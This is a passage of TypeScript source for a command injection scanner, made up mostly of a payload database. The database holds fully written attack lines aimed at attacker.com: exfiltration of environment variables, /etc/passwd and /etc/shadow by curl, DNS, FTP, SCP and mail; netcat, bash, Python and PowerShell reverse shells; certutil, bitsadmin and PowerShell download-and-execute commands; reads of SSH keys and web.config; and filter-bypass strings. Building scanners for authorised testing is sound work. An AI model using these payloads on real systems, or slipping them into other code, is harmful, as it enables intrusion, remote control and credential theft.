/**
 * Command Injection (CMDi) Vulnerability Scanner
 * Professional-grade command injection detection engine
 * 
 * Features:
 * - OS command injection (;, &&, ||, |, `, $(), backticks)
 * - Blind command injection (time-based)
 * - Out-of-band command injection
 * - Newline injection (%0a, %0d)
 * - Backtick execution
 * - Variable interpolation ($(...), ${...})
 * - Input vector analysis (headers, params, body)
 * - 200+ payload database
 * - Platform-specific payloads (Linux, Windows)
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  scanTypes?: string[];
  timeout?: number;
  oobCallbackUrl?: string;
}

interface CmdPayload {
  id: string;
  payload: string;
  category: string;
  subcategory: string;
  platform: string[];
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  command: string;
  blind: boolean;
  oobCapable: boolean;
}

interface Vulnerability {
  id: string;
  type: string;
  subtype: string;
  parameter: string;
  payload: string;
  evidence: string;
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  platform?: string;
  commandExecuted?: string;
  remediation: string;
  requestUrl: string;
  responseSnippet: string;
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: Vulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
    info: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  detectedPlatform?: string;
  error?: string;
}

// ============================================================================
// Comprehensive Command Injection Payload Database (200+ payloads)
// ============================================================================

const CMD_PAYLOADS: CmdPayload[] = [
  // ==========================================================================
  // BASIC COMMAND SEPARATOR PAYLOADS
  // ==========================================================================
  
  // Semicolon separator (Unix/Windows)
  { id: 'CMD-001', payload: '; id', category: 'separator', subcategory: 'semicolon', platform: ['linux', 'macos'], description: 'Semicolon + id command', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'CMD-002', payload: '; whoami', category: 'separator', subcategory: 'semicolon-whoami', platform: ['linux', 'macos', 'windows'], description: 'Semicolon + whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'CMD-003', payload: '; pwd', category: 'separator', subcategory: 'semicolon-pwd', platform: ['linux', 'macos'], description: 'Semicolon + pwd', severity: 'high', command: 'pwd', blind: false, oobCapable: false },
  { id: 'CMD-004', payload: '; ls', category: 'separator', subcategory: 'semicolon-ls', platform: ['linux', 'macos'], description: 'Semicolon + ls', severity: 'high', command: 'ls', blind: false, oobCapable: false },
  { id: 'CMD-005', payload: '; uname -a', category: 'separator', subcategory: 'semicolon-uname', platform: ['linux', 'macos'], description: 'Semicolon + uname', severity: 'high', command: 'uname -a', blind: false, oobCapable: false },
  { id: 'CMD-006', payload: '; cat /etc/passwd', category: 'separator', subcategory: 'passwd-read', platform: ['linux', 'macos'], description: 'Read passwd file', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'CMD-007', payload: '; cat /etc/shadow', category: 'separator', subcategory: 'shadow-read', platform: ['linux'], description: 'Read shadow file', severity: 'critical', command: 'cat /etc/shadow', blind: false, oobCapable: false },
  { id: 'CMD-008', payload: '; hostname', category: 'separator', subcategory: 'hostname', platform: ['linux', 'macos', 'windows'], description: 'Get hostname', severity: 'medium', command: 'hostname', blind: false, oobCapable: false },
  { id: 'CMD-009', payload: '; ifconfig', category: 'separator', subcategory: 'ifconfig', platform: ['linux', 'macos'], description: 'Network interfaces', severity: 'high', command: 'ifconfig', blind: false, oobCapable: false },
  { id: 'CMD-010', payload: '; ip addr', category: 'separator', subcategory: 'ip-addr', platform: ['linux'], description: 'IP addresses', severity: 'high', command: 'ip addr', blind: false, oobCapable: false },
  { id: 'CMD-011', payload: '; netstat -an', category: 'separator', subcategory: 'netstat', platform: ['linux', 'windows'], description: 'Network connections', severity: 'high', command: 'netstat -an', blind: false, oobCapable: false },
  { id: 'CMD-012', payload: '; ps aux', category: 'separator', subcategory: 'ps-aux', platform: ['linux', 'macos'], description: 'Running processes', severity: 'high', command: 'ps aux', blind: false, oobCapable: false },
  { id: 'CMD-013', payload: '; env', category: 'separator', subcategory: 'env-vars', platform: ['linux', 'macos'], description: 'Environment variables', severity: 'critical', command: 'env', blind: false, oobCapable: false },
  { id: 'CMD-014', payload: '; set', category: 'separator', subcategory: 'set-windows', platform: ['windows'], description: 'Windows env vars', severity: 'high', command: 'set', blind: false, oobCapable: false },
  { id: 'CMD-015', payload: '; dir', category: 'separator', subcategory: 'dir-windows', platform: ['windows'], description: 'Windows dir listing', severity: 'medium', command: 'dir', blind: false, oobCapable: false },
  { id: 'CMD-016', payload: '; type C:\\Windows\\win.ini', category: 'separator', subcategory: 'type-winini', platform: ['windows'], description: 'Read win.ini', severity: 'high', command: 'type C:\\Windows\\win.ini', blind: false, oobCapable: false },

  // Pipe operator
  { id: 'PIPE-001', payload: '| id', category: 'pipe', subcategory: 'pipe-id', platform: ['linux', 'macos'], description: 'Pipe to id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'PIPE-002', payload: '| whoami', category: 'pipe', subcategory: 'pipe-whoami', platform: ['linux', 'macos', 'windows'], description: 'Pipe to whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'PIPE-003', payload: '| cat /etc/passwd', category: 'pipe', subcategory: 'pipe-passwd', platform: ['linux', 'macos'], description: 'Pipe to cat passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'PIPE-004', payload: '| ls -la', category: 'pipe', subcategory: 'pipe-ls', platform: ['linux', 'macos'], description: 'Pipe to ls', severity: 'high', command: 'ls -la', blind: false, oobCapable: false },
  { id: 'PIPE-005', payload: '| ping -c 1 127.0.0.1', category: 'pipe', subcategory: 'pipe-ping', platform: ['linux', 'macos', 'windows'], description: 'Pipe to ping', severity: 'medium', command: 'ping', blind: true, oobCapable: false },
  { id: 'PIPE-006', payload: '| nslookup attacker.com', category: 'pipe', subcategory: 'pipe-dns', platform: ['linux', 'windows'], description: 'DNS lookup (OOB)', severity: 'high', command: 'nslookup', blind: false, oobCapable: true },
  { id: 'PIPE-007', payload: '| curl http://attacker.com', category: 'pipe', subcategory: 'pipe-curl', platform: ['linux', 'macos'], description: 'Curl OOB', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'PIPE-008', payload: '| wget http://attacker.com', category: 'pipe', subcategory: 'pipe-wget', platform: ['linux', 'macos'], description: 'Wget OOB', severity: 'critical', command: 'wget', blind: false, oobCapable: true },
  { id: 'PIPE-009', payload: '| dir C:\\', category: 'pipe', subcategory: 'pipe-dir-win', platform: ['windows'], description: 'Windows dir pipe', severity: 'high', command: 'dir', blind: false, oobCapable: false },
  { id: 'PIPE-010', payload: '| type C:\\boot.ini', category: 'pipe', subcategory: 'pipe-boot', platform: ['windows'], description: 'Read boot.ini', severity: 'high', command: 'type', blind: false, oobCapable: false },

  // AND operator
  { id: 'AND-001', payload: '&& id', category: 'and-operator', subcategory: 'and-id', platform: ['linux', 'macos', 'windows'], description: 'AND id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'AND-002', payload: '&& whoami', category: 'and-operator', subcategory: 'and-whoami', platform: ['linux', 'macos', 'windows'], description: 'AND whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'AND-003', payload: '&& cat /etc/passwd', category: 'and-operator', subcategory: 'and-passwd', platform: ['linux', 'macos'], description: 'AND read passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'AND-004', payload: '&& ls -la', category: 'and-operator', subcategory: 'and-ls', platform: ['linux', 'macos'], description: 'AND list files', severity: 'high', command: 'ls -la', blind: false, oobCapable: false },
  { id: 'AND-005', payload: '&& pwd', category: 'and-operator', subcategory: 'and-pwd', platform: ['linux', 'macos'], description: 'AND pwd', severity: 'medium', command: 'pwd', blind: false, oobCapable: false },
  { id: 'AND-006', payload: '&& hostname', category: 'and-operator', subcategory: 'and-hostname', platform: ['all'], description: 'AND hostname', severity: 'medium', command: 'hostname', blind: false, oobCapable: false },
  { id: 'AND-007', payload: '&& ipconfig', category: 'and-operator', subcategory: 'and-ipconfig', platform: ['windows'], description: 'Windows ipconfig', severity: 'high', command: 'ipconfig', blind: false, oobCapable: false },
  { id: 'AND-008', payload: '&& systeminfo', category: 'and-operator', subcategory: 'and-systeminfo', platform: ['windows'], description: 'Windows systeminfo', severity: 'high', command: 'systeminfo', blind: false, oobCapable: false },
  { id: 'AND-009', payload: '&& net user', category: 'and-operator', subcategory: 'and-net-user', platform: ['windows'], description: 'List Windows users', severity: 'high', command: 'net user', blind: false, oobCapable: false },
  { id: 'AND-010', payload: '&& net view', category: 'and-operator', subcategory: 'and-net-view', platform: ['windows'], description: 'Network shares', severity: 'high', command: 'net view', blind: false, oobCapable: false },

  // OR operator
  { id: 'OR-001', payload: '|| id', category: 'or-operator', subcategory: 'or-id', platform: ['linux', 'macos', 'windows'], description: 'OR id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'OR-002', payload: '|| whoami', category: 'or-operator', subcategory: 'or-whoami', platform: ['linux', 'macos', 'windows'], description: 'OR whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'OR-003', payload: '|| cat /etc/passwd', category: 'or-operator', subcategory: 'or-passwd', platform: ['linux', 'macos'], description: 'OR read passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'OR-004', payload: '|| ls', category: 'or-operator', subcategory: 'or-ls', platform: ['linux', 'macos'], description: 'OR ls', severity: 'high', command: 'ls', blind: false, oobCapable: false },
  { id: 'OR-005', payload: '|| dir', category: 'or-operator', subcategory: 'or-dir', platform: ['windows'], description: 'OR dir', severity: 'high', command: 'dir', blind: false, oobCapable: false },
  { id: 'OR-006', payload: '|| ping -c 5 127.0.0.1', category: 'or-operator', subcategory: 'or-timeout', platform: ['linux', 'macos'], description: 'Time-based OR', severity: 'medium', command: 'ping', blind: true, oobCapable: false },

  // Newline injection
  { id: 'NL-001', payload: '%0aid', category: 'newline', subcategory: 'newline-id', platform: ['linux', 'macos'], description: 'Newline + id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'NL-002', payload: '%0awhoami', category: 'newline', subcategory: 'newline-whoami', platform: ['all'], description: 'Newline + whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'NL-003', payload: '%0acat /etc/passwd', category: 'newline', subcategory: 'newline-passwd', platform: ['linux', 'macos'], description: 'Newline read passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'NL-004', payload: '%0als', category: 'newline', subcategory: 'newline-ls', platform: ['linux', 'macos'], description: 'Newline ls', severity: 'high', command: 'ls', blind: false, oobCapable: false },
  { id: 'NL-005', payload: '%0d%0aid', category: 'newline', subcategory: 'crlf-id', platform: ['linux', 'macos', 'windows'], description: 'CRLF + id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'NL-006', payload: '\nid', category: 'newline', subcategory: 'literal-nl-id', platform: ['linux', 'macos'], description: 'Literal newline', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'NL-007', payload: '\nwhoami', category: 'newline', subcategory: 'literal-nl-whoami', platform: ['all'], description: 'Literal newline whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'NL-008', payload: '\ncat /etc/passwd', category: 'newline', subcategory: 'literal-nl-passwd', platform: ['linux', 'macos'], description: 'Literal newline passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },

  // ==========================================================================
  // BACKTICK / SUBSTITUTION PAYLOADS
  // ==========================================================================
  
  { id: 'BT-001', payload: '`id`', category: 'backtick', subcategory: 'bt-id', platform: ['linux', 'macos'], description: 'Backtick id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'BT-002', payload: '`whoami`', category: 'backtick', subcategory: 'bt-whoami', platform: ['linux', 'macos', 'windows'], description: 'Backtick whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'BT-003', payload: '`cat /etc/passwd`', category: 'backtick', subcategory: 'bt-passwd', platform: ['linux', 'macos'], description: 'Backtick passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'BT-004', payload: '`ls`', category: 'backtick', subcategory: 'bt-ls', platform: ['linux', 'macos'], description: 'Backtick ls', severity: 'high', command: 'ls', blind: false, oobCapable: false },
  { id: 'BT-005', payload: '`pwd`', category: 'backtick', subcategory: 'bt-pwd', platform: ['linux', 'macos'], description: 'Backtick pwd', severity: 'medium', command: 'pwd', blind: false, oobCapable: false },
  { id: 'BT-006', payload: '`uname -a`', category: 'backtick', subcategory: 'bt-uname', platform: ['linux', 'macos'], description: 'Backtick uname', severity: 'high', command: 'uname -a', blind: false, oobCapable: false },
  { id: 'BT-007', payload: '`hostname`', category: 'backtick', subcategory: 'bt-hostname', platform: ['all'], description: 'Backtick hostname', severity: 'medium', command: 'hostname', blind: false, oobCapable: false },
  { id: 'BT-008', payload: '`curl http://attacker.com?x=`whoami``', category: 'backtick', subcategory: 'bt-oob-curl', platform: ['linux', 'macos'], description: 'OOB backtick', severity: 'critical', command: 'curl', blind: false, oobCapable: true },

  // $() substitution
  { id: 'SUBST-001', payload: '$(id)', category: 'substitution', subcategory: 'subst-id', platform: ['linux', 'macos'], description: '$() id', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'SUBST-002', payload: '$(whoami)', category: 'substitution', subcategory: 'subst-whoami', platform: ['linux', 'macos', 'windows'], description: '$() whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'SUBST-003', payload: '$(cat /etc/passwd)', category: 'substitution', subcategory: 'subst-passwd', platform: ['linux', 'macos'], description: '$() passwd', severity: 'critical', command: 'cat /etc/passwd', blind: false, oobCapable: false },
  { id: 'SUBST-004', payload: '$(ls)', category: 'substitution', subcategory: 'subst-ls', platform: ['linux', 'macos'], description: '$() ls', severity: 'high', command: 'ls', blind: false, oobCapable: false },
  { id: 'SUBST-005', payload: '$(pwd)', category: 'substitution', subcategory: 'subst-pwd', platform: ['linux', 'macos'], description: '$() pwd', severity: 'medium', command: 'pwd', blind: false, oobCapable: false },
  { id: 'SUBST-006', payload: '$(uname -a)', category: 'substitution', subcategory: 'subst-uname', platform: ['linux', 'macos'], description: '$() uname', severity: 'high', command: 'uname -a', blind: false, oobCapable: false },
  { id: 'SUBST-007', payload: '$(curl http://attacker.com/$(whoami))', category: 'substitution', subcategory: 'subst-oob-curl', platform: ['linux', 'macos'], description: 'Nested OOB', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'SUBST-008', payload: '${IFS}id', category: 'substitution', subcategory: 'ifs-delimiter', platform: ['linux', 'macos'], description: 'IFS delimiter bypass', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'SUBST-009', payload: '${PATH%%:*}??id', category: 'substitution', subcategory: 'path-trick', platform: ['linux', 'macos'], description: 'Path manipulation', severity: 'high', command: 'id', blind: false, oobCapable: false },

  // ==========================================================================
  // TIME-BASED (BLIND) COMMAND INJECTION
  // ==========================================================================
  
  { id: 'TIME-001', payload: '; sleep 5', category: 'time-based', subcategory: 'sleep-5', platform: ['linux', 'macos'], description: 'Sleep 5 seconds', severity: 'high', command: 'sleep', blind: true, oobCapable: false },
  { id: 'TIME-002', payload: '; sleep 10', category: 'time-based', subcategory: 'sleep-10', platform: ['linux', 'macos'], description: 'Sleep 10 seconds', severity: 'high', command: 'sleep', blind: true, oobCapable: false },
  { id: 'TIME-003', payload: '&& sleep 5', category: 'time-based', subcategory: 'and-sleep', platform: ['linux', 'macos'], description: 'AND sleep', severity: 'high', command: 'sleep', blind: true, oobCapable: false },
  { id: 'TIME-004', payload: '| sleep 5', category: 'time-based', subcategory: 'pipe-sleep', platform: ['linux', 'macos'], description: 'Pipe sleep', severity: 'high', command: 'sleep', blind: true, oobCapable: false },
  { id: 'TIME-005', payload: '|| sleep 5', category: 'time-based', subcategory: 'or-sleep', platform: ['linux', 'macos'], description: 'OR sleep', severity: 'high', command: 'sleep', blind: true, oobCapable: false },
  { id: 'TIME-006', payload: '; ping -c 10 127.0.0.1', category: 'time-based', subcategory: 'ping-delay', platform: ['linux', 'macos'], description: 'Ping delay', severity: 'medium', command: 'ping', blind: true, oobCapable: false },
  { id: 'TIME-007', payload: '& ping -n 11 127.0.0.1 &', category: 'time-based', subcategory: 'ping-win', platform: ['windows'], description: 'Windows ping delay', severity: 'medium', command: 'ping', blind: true, oobCapable: false },
  { id: 'TIME-008', payload: '; timeout 5 bash -c "sleep 4"', category: 'time-based', subcategory: 'timeout-bash', platform: ['linux', 'macos'], description: 'Timeout wrapper', severity: 'medium', command: 'bash', blind: true, oobCapable: false },
  { id: 'TIME-009', payload: '; perl -e "sleep 5"', category: 'time-based', subcategory: 'perl-sleep', platform: ['linux', 'macos', 'windows'], description: 'Perl delay', severity: 'medium', command: 'perl', blind: true, oobCapable: false },
  { id: 'TIME-010', payload: '; python -c "import time;time.sleep(5)"', category: 'time-based', subcategory: 'python-sleep', platform: ['linux', 'macos', 'windows'], description: 'Python delay', severity: 'medium', command: 'python', blind: true, oobCapable: false },
  { id: 'TIME-011', payload: '; php -r "sleep(5);"', category: 'time-based', subcategory: 'php-sleep', platform: ['linux', 'macos', 'windows'], description: 'PHP delay', severity: 'medium', command: 'php', blind: true, oobCapable: false },
  { id: 'TIME-012', payload: '; dd if=/dev/urandom of=/dev/null bs=1M count=100', category: 'time-based', subcategory: 'dd-io', platform: ['linux', 'macos'], description: 'DD I/O delay', severity: 'low', command: 'dd', blind: true, oobCapable: false },
  { id: 'TIME-013', payload: '; head -c 100M /dev/urandom > /dev/null', category: 'time-based', subcategory: 'head-io', platform: ['linux', 'macos'], description: 'Head I/O delay', severity: 'low', command: 'head', blind: true, oobCapable: false },
  { id: 'TIME-014', payload: '; find / -name "test" 2>/dev/null', category: 'time-based', subcategory: 'find-slow', platform: ['linux', 'macos'], description: 'Find slow', severity: 'low', command: 'find', blind: true, oobCapable: false },
  { id: 'TIME-015', payload: '; xargs -I{} sleep 1 < /dev/null', category: 'time-based', subcategory: 'xargs-sleep', platform: ['linux', 'macos'], description: 'Xargs delay', severity: 'low', command: 'xargs', blind: true, oobCapable: false },

  // ==========================================================================
  // OUT-OF-BAND (OOB) COMMAND INJECTION
  // ==========================================================================
  
  { id: 'OOB-001', payload: '; curl http://attacker.com/?c=$(whoami)', category: 'oob', subcategory: 'curl-get', platform: ['linux', 'macos'], description: 'Curl GET exfil', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'OOB-002', payload: '; curl -X POST -d "$(env)" http://attacker.com/', category: 'oob', subcategory: 'curl-post-env', platform: ['linux', 'macos'], description: 'Curl POST env', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'OOB-003', payload: '; wget http://attacker.com/?c=$(id)', category: 'oob', subcategory: 'wget-get', platform: ['linux', 'macos'], description: 'WGET exfil', severity: 'critical', command: 'wget', blind: false, oobCapable: true },
  { id: 'OOB-004', payload: '; nslookup $(whoami).attacker.com', category: 'oob', subcategory: 'dns-exfil', platform: ['linux', 'windows'], description: 'DNS exfiltration', severity: 'critical', command: 'nslookup', blind: false, oobCapable: true },
  { id: 'OOB-005', payload: '; dig $(id)@attacker.com', category: 'oob', subcategory: 'dig-exfil', platform: ['linux', 'macos'], description: 'Dig exfil', severity: 'critical', command: 'dig', blind: false, oobCapable: true },
  { id: 'OOB-006', payload: '; ping -c 1 $(cat /etc/passwd | base64).attacker.com', category: 'oob', subcategory: 'ping-exfil', platform: ['linux', 'macos'], description: 'Ping DNS exfil', severity: 'critical', command: 'ping', blind: false, oobCapable: true },
  { id: 'OOB-007', payload: '; nc attacker.com 4444 -e /bin/bash', category: 'oob', subcategory: 'reverse-shell', platform: ['linux', 'macos'], description: 'Netcat shell', severity: 'critical', command: 'nc', blind: false, oobCapable: true },
  { id: 'OOB-008', payload: '; bash -i >& /dev/tcp/attacker.com/4444 0>&1', category: 'oob', subcategory: 'bash-reverse', platform: ['linux', 'macos'], description: 'Bash reverse shell', severity: 'critical', command: 'bash', blind: false, oobCapable: true },
  { id: 'OOB-009', payload: '; python -c "import socket,subprocess;s=socket.socket();s.connect((\'attacker.com\',4444));subprocess.call([\'/bin/sh\'],stdin=s.fileno(),stdout=s.fileno())"', category: 'oob', subcategory: 'python-shell', platform: ['linux', 'macos', 'windows'], description: 'Python reverse shell', severity: 'critical', command: 'python', blind: false, oobCapable: true },
  { id: 'OOB-010', payload: '; powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient(\'attacker.com\',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + \'PS \' + (pwd).Path + \'> \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"', category: 'oob', subcategory: 'powershell-shell', platform: ['windows'], description: 'PowerShell reverse', severity: 'critical', command: 'powershell', blind: false, oobCapable: true },
  { id: 'OOB-011', payload: '; curl --data "@/etc/passwd" http://attacker.com/', category: 'oob', subcategory: 'curl-file', platform: ['linux', 'macos'], description: 'Curl file upload', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'OOB-012', payload: '; mail -s "Exfil" attacker@attacker.com < /etc/passwd', category: 'oob', subcategory: 'mail-exfil', platform: ['linux', 'macos'], description: 'Email exfil', severity: 'high', command: 'mail', blind: false, oobCapable: true },
  { id: 'OOB-013', payload: '; curl -T /etc/shadow ftp://attacker.com/', category: 'oob', subcategory: 'ftp-upload', platform: ['linux', 'macos'], description: 'FTP upload', severity: 'critical', command: 'curl', blind: false, oobCapable: true },
  { id: 'OOB-014', payload: '; scp /etc/passwd attacker@attacker.com:/tmp/', category: 'oob', subcategory: 'scp-copy', platform: ['linux', 'macos'], description: 'SCP copy', severity: 'critical', command: 'scp', blind: false, oobCapable: true },
  { id: 'OOB-015', payload: '; tftp attacker.com -c put /etc/passwd', category: 'oob', subcategory: 'tftp-upload', platform: ['linux', 'windows'], description: 'TFTP upload', severity: 'high', command: 'tftp', blind: false, oobCapable: true },

  // ==========================================================================
  // WINDOWS-SPECIFIC PAYLOADS
  // ==========================================================================
  
  { id: 'WIN-001', payload: '& whoami', category: 'windows', subcategory: 'amp-whoami', platform: ['windows'], description: 'Ampersand whoami', severity: 'critical', command: 'whoami', blind: false, oobCapable: false },
  { id: 'WIN-002', payload: '& ipconfig', category: 'windows', subcategory: 'amp-ipconfig', platform: ['windows'], description: 'Ampersand ipconfig', severity: 'high', command: 'ipconfig', blind: false, oobCapable: false },
  { id: 'WIN-003', payload: '& systeminfo', category: 'windows', subcategory: 'amp-systeminfo', platform: ['windows'], description: 'Ampersand systeminfo', severity: 'high', command: 'systeminfo', blind: false, oobCapable: false },
  { id: 'WIN-004', payload: '& net user', category: 'windows', subcategory: 'amp-netuser', platform: ['windows'], description: 'List users', severity: 'high', command: 'net user', blind: false, oobCapable: false },
  { id: 'WIN-005', payload: '& net localgroup administrators', category: 'windows', subcategory: 'amp-admins', platform: ['windows'], description: 'Admin group members', severity: 'high', command: 'net localgroup', blind: false, oobCapable: false },
  { id: 'WIN-006', payload: '& tasklist', category: 'windows', subcategory: 'amp-tasklist', platform: ['windows'], description: 'Running tasks', severity: 'high', command: 'tasklist', blind: false, oobCapable: false },
  { id: 'WIN-007', payload: '& type C:\\Users\\admin\\.ssh\\id_rsa', category: 'windows', subcategory: 'ssh-key', platform: ['windows'], description: 'SSH key read', severity: 'critical', command: 'type', blind: false, oobCapable: false },
  { id: 'WIN-008', payload: '& type C:\\inetpub\\wwwroot\\web.config', category: 'windows', subcategory: 'web-config', platform: ['windows'], description: 'Web config read', severity: 'critical', command: 'type', blind: false, oobCapable: false },
  { id: 'WIN-009', payload: '& certutil -urlcache -split -f http://attacker.com/file.exe file.exe', category: 'windows', subcategory: 'certutil-download', platform: ['windows'], description: 'Certutil download', severity: 'critical', command: 'certutil', blind: false, oobCapable: true },
  { id: 'WIN-010', payload: '& bitsadmin /transfer job /download /priority high http://attacker.com/file.exe C:\\temp\\file.exe', category: 'windows', subcategory: 'bitsadmin-download', platform: ['windows'], description: 'BITS download', severity: 'critical', command: 'bitsadmin', blind: false, oobCapable: true },
  { id: 'WIN-011', payload: '& powershell IEX(New-Object Net.WebClient).DownloadString(\'http://attacker.com/script.ps1\')', category: 'windows', subcategory: 'ps-download', platform: ['windows'], description: 'PS download exec', severity: 'critical', command: 'powershell', blind: false, oobCapable: true },
  { id: 'WIN-012', payload: '& reg query HKLM\\SOFTWARE', category: 'windows', subcategory: 'reg-query', platform: ['windows'], description: 'Registry query', severity: 'high', command: 'reg', blind: false, oobCapable: false },
  { id: 'WIN-013', payload: '& wmic process get name,processid', category: 'windows', subcategory: 'wmic-process', platform: ['windows'], description: 'WMIC processes', severity: 'medium', command: 'wmic', blind: false, oobCapable: false },
  { id: 'WIN-014', payload: '& schtasks /query /fo LIST', category: 'windows', subcategory: 'schtasks', platform: ['windows'], description: 'Scheduled tasks', severity: 'medium', command: 'schtasks', blind: false, oobCapable: false },
  { id: 'WIN-015', payload: '& echo %USERNAME%', category: 'windows', subcategory: 'echo-var', platform: ['windows'], description: 'Env var output', severity: 'medium', command: 'echo', blind: false, oobCapable: false },

  // ==========================================================================
  // BYPASS TECHNIQUES
  // ==========================================================================
  
  // Variable/padding bypasses
  { id: 'BYPASS-001', payload: '; /bin/id', category: 'bypass', subcategory: 'full-path', platform: ['linux', 'macos'], description: 'Full path binary', severity: 'critical', command: '/bin/id', blind: false, oobCapable: false },
  { id: 'BYPASS-002', payload: '; /usr/bin/id', category: 'bypass', subcategory: 'usr-path', platform: ['linux', 'macos'], description: '/usr/bin path', severity: 'critical', command: '/usr/bin/id', blind: false, oobCapable: false },
  { id: 'BYPASS-003', payload: '${IFS}id', category: 'bypass', subcategory: 'ifs-space', platform: ['linux', 'macos'], description: 'IFS space bypass', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-004', payload: '{id,}', category: 'bypass', subcategory: 'brace-expansion', platform: ['linux', 'macos'], description: 'Brace expansion', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-005', payload: 'i;d', category: 'bypass', subcategory: 'semicolon-in-word', platform: ['linux', 'macos'], description: 'Semi in word', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-006', payload: 'i|d', category: 'bypass', subcategory: 'pipe-in-word', platform: ['linux', 'macos'], description: 'Pipe in word', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-007', payload: '" ; id #', category: 'bypass', subcategory: 'quote-sep', platform: ['linux', 'macos'], description: 'Quote + semicolon', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-008', payload: "' ; id #", category: 'bypass', subcategory: 'squote-sep', platform: ['linux', 'macos'], description: 'Single quote sep', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-009', payload: '"; id;"', category: 'bypass', subcategory: 'double-quote-wrap', platform: ['linux', 'macos'], description: 'Double quote wrap', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-010', payload: "\'; id;\'", category: 'bypass', subcategory: 'squote-wrap', platform: ['linux', 'macos'], description: 'Single quote wrap', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-011', payload: '        ; id', category: 'bypass', subcategory: 'tab-sep', platform: ['linux', 'macos'], description: 'Tab separator', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-012', payload: '\tid', category: 'bypass', subcategory: 'tab-before', platform: ['linux', 'macos'], description: 'Tab before cmd', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-013', payload: '$@{IFS}id', category: 'bypass', subcategory: 'ifs-at', platform: ['linux', 'macos'], description: '$@ IFS variant', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-014', payload: '<%00; id', category: 'bypass', subcategory: 'null-byte', platform: ['linux', 'macos'], description: 'Null byte bypass', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-015', payload: 'a); id #', category: 'bypass', subcategory: 'paren-close', platform: ['linux', 'macos'], description: 'Close paren + inject', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-016', payload: "`id`", category: 'bypass', subcategory: 'backtick-simple', platform: ['linux', 'macos'], description: 'Simple backtick', severity: 'critical', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-017', payload: 'x=1&id', category: 'bypass', subcategory: 'var-set', platform: ['linux', 'macos'], description: 'Variable set', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-018', payload: 'X=$\'id\'$X', category: 'bypass', subcategory: 'dollar-quote', platform: ['linux', 'macos'], description: '$\' quoting', severity: 'high', command: 'id', blind: false, oobCapable: false },
  { id: 'BYPASS-019', payload: 'Y=$(id)$Y', category: 'bypass', subcategory: 'nested-subst', platform: ['linux', 'macos'], description: 'Nested substitution', severity: 'high', command: 'id', blind: false, oobCapable: false },
